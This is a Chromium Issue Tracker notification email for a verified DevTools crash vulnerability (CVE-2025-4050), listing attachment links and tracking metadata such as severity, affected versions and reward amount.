> Screenshot\_20260227\_011831.jpg
> View
> <https://issues.chromium.org/action/issues/409342999/attachments/83625944?download=false>
> Download
> <https://issues.chromium.org/action/issues/409342999/attachments/83625944?download=true>
> 
> Screenshot\_20261014\_223325.jpg
> View
> <https://issues.chromium.org/action/issues/409342999/attachments/83625945?download=false>
> Download
> <https://issues.chromium.org/action/issues/409342999/attachments/83625945?download=true>
> 
> Generated by Google IssueTracker notification system.
> 
> You're receiving this email because you have the following role(s) on the
> issue: subscribed
> Unsubscribe from this issue
> <https://issues.chromium.org/issues/409342999?unsubscribe=true>.

---

Reference Info: 409342999 page crash after breakpoint and resume, and in other cases
component: Public Trackers > 1362134 > Chromium > Platform > DevTools
status: Verified
reporter: [st...@gmail.com](mailto:st...@gmail.com)
assignee: [is...@chromium.org](mailto:is...@chromium.org)
verifier: [pa...@google.com](mailto:pa...@google.com)
cc: [pg...@google.com](mailto:pg...@google.com), [st...@gmail.com](mailto:st...@gmail.com)
collaborators: [se...@chromium.org](mailto:se...@chromium.org)
type: Vulnerability
access level: Default access
priority: P1
severity: S2
found in: 135, 136, 137
verified in: 137, 137.0.7123.0
hotlist: 460145875, Chromium-Regression, CVE\_description-submitted, external\_security\_report, hasBisect-per-revision, Needs-Feedback, Needs-Triage-M135, RegressedIn-135, reward-inprocess, Security\_Impact-Stable, Triaged-ET, Я казав тобі, друже, доки не вийде правда
retention: Component default
BuildNumber: 135.0.0.0
Chromium Labels: allpublic
Component Ancestor Tags: Platform, Platform>DevTools
Component Tags: Platform>DevTools
CVE: 2025-4050
Merge: Merged-13.6
Milestone: 135
OS: Linux, Mac, Windows, ChromeOS
Security\_Release: 0-M136
vrp-reward: 2000

Generated by Google IssueTracker notification system.

You're receiving this email because you have the following role(s) on the issue: subscribed
Unsubscribe from this issue.

---
*Data from [Chromium Issue Tracker](https://issues.chromium.org/issues/443647702)*
